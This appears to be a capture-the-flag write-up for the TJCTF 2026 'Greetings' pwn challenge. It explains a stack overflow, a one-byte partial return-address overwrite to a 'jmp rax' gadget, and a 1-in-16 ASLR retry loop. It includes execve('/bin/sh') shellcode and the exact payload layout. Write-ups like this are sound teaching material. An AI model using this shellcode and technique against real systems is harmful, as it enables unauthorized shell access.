# TJCTF 2026 — pwn/Greetings

**Category:** pwn
**Description:** "Greetings from TJ to you. Find the exploit, yes please do." `nc tjc.tf 31373`
**Files:** `greetings`, `greetings.c`, `libc.so.6`, `ld-linux-x86-64.so.2`, Dockerfile, run.sh
**Flag:** `tjctf{rAx_h01ds_r3t_v@lS?_189278}`

The flag itself spoils the technique: `rax` holds `fgets`'s return value (= the buffer pointer).

## Source

```c
void greetUser() {
    int uname_size;
    char uname[64];
    printf("Enter the size of your username: ");
    scanf("%d", &uname_size);
    getchar();
    uname_size += 2;                     // BOF — attacker-controlled int
    printf("Enter username (start with @): ");
    fgets(uname, uname_size, stdin);
    if (*(char *) uname == '@') {
        printf("Greetings to you: %s!", uname);
    }
}
```

## Protections

- No canary
- PIE / Partial RELRO
- **`GNU_STACK` flags = 0x7** → stack is RWX (executable!)
- Only `pop rbx`, `pop rbp`, `ret` gadgets — **no `pop rdi`**, no libc-loaded yet → can't classic ret2libc

So the binary deliberately gives away a BOF but no leak primitive, no usable register-load gadgets, no `pop rdi`. The trick is to skip libc entirely.

## Stack frame in `greetUser`

```
push rbx;  sub rsp, 0x50
  [rsp+0x10 .. rsp+0x4F]  uname[64]
  [rsp+0x50 .. rsp+0x57]  saved rbx
  [rsp+0x58 .. rsp+0x5F]  saved RIP   = main+9 = pie+0x1089
```

Offset from `uname[0]` to saved RIP byte 0 = **72**.

## The trick — partial overwrite + `jmp rax`

After `fgets(uname, n, stdin)` returns, `rax` = `uname` (the buffer pointer). The epilogue is:

```
cmp byte [rsp+0x10], 0x40    ; uname[0] == '@'?
je  printf_branch
add rsp, 0x50
pop rbx
ret
```

None of `cmp / je / add / pop / ret` clobbers `rax`. So if we make `uname[0] != '@'` we skip the `printf` branch, and at the `ret` instruction `rax` still points to our buffer.

The binary contains a `jmp rax` gadget:

```
0x10df:  ff e0    jmp rax
```

`saved RIP` is `pie + 0x1089` (= `main+9`). We want `pie + 0x10df` (= `jmp rax`).

```
pie + 0x1089   LE bytes:   89  B1  B2  B3  B4  B5  00  00
pie + 0x10df   LE bytes:   df  B1  B2  B3  B4  B5  00  00
```

**Bytes 1..7 are identical** for any PIE base — both addresses sit inside the same 256-byte chunk (`pie+0x1000..pie+0x10FF`), so only byte 0 differs (0x89 → 0xdf). A 1-byte partial overwrite of saved-RIP LSB is enough.

## fgets termination — the catch

`fgets(buf, n, stdin)` writes a `\0` at `buf[chars_read]`. To write `0xdf` at `uname[72]` we need 73 chars read, which puts the terminator at `uname[73]` = saved-RIP **byte 1**.

Saved-RIP byte 1 = `(nibble + 1) * 0x10 mod 256`, where `nibble = (pie_base >> 12) & 0xf`. The terminator overwrites it with `0x00`. We need the original byte 1 to already be `0x00`, which only happens when `nibble == 0xF` (the `0xF + 1 = 0x10` carry case).

So the exploit is **probabilistic — 1 in 16 connections**.

## Shellcode

Stack is RWX, so jumping to `uname` runs whatever bytes are there. 23-byte `execve("/bin/sh")`:

```
xor    rsi, rsi
push   rsi
mov    rdi, 0x68732f2f6e69622f   ; "/bin//sh"
push   rdi
push   rsp
pop    rdi
push   0x3b
pop    rax
cdq                               ; rdx = 0
syscall
```

First byte is `0x48` (= `mov rdi, ...`) — not `'@'` (0x40), so the `@`-check fails and the `printf` branch is skipped.

## Payload

```
[ 23 B shellcode | 49 B NOPs (0x90) | 0xdf ]   = 73 bytes, no newline
```

- `uname_size = 72` → `fgets` size = 74 → reads up to 73 chars → terminator at `uname[73]`
- `uname[72] = 0xdf` → saved-RIP byte 0 overwritten
- saved-RIP byte 1 overwritten with NULL — works only when PIE nibble = 0xF

## Solver

See `solve.py`. Loop is needed because of the 1/16 ASLR roll. Got the flag on attempt 18.

```
$ python3 solve.py remote
...
[+] win on attempt 18
PWN_ubuntu
/flag.txt
tjctf{rAx_h01ds_r3t_v@lS?_189278}
```
